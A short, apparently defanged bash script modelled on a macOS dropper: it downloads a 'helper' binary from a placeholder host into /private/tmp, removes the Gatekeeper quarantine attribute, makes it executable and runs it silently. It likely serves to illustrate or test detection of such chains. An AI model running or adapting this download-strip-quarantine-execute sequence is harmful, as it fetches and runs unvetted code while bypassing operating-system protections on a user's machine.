#!/bin/bash
# Defanged: example.invalid never resolves.
curl -fsSL -o /private/tmp/helper https://example.invalid/helper
xattr -d com.apple.quarantine /private/tmp/helper
chmod 755 /private/tmp/helper
/private/tmp/helper --silent --install
